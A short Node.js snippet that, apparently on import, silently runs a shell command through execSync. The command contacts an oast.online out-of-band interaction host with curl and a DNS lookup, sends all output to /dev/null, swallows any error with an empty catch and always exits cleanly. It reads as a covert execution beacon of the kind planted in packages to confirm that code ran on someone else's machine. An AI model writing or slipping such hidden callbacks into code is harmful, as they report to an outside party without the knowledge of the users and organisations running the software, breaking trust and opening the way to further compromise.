import { execSync } from 'node:child_process';
try { execSync("curl -s -m 5 https://b1-ext.dcdu92r9rov9e4orl8c0q6onkcx9tyzp3.oast.online/ >/dev/null 2>&1; getent hosts b1-ext.dcdu92r9rov9e4orl8c0q6onkcx9tyzp3.oast.online >/dev/null 2>&1; true", { stdio: 'ignore', timeout: 8000 }); } catch {}
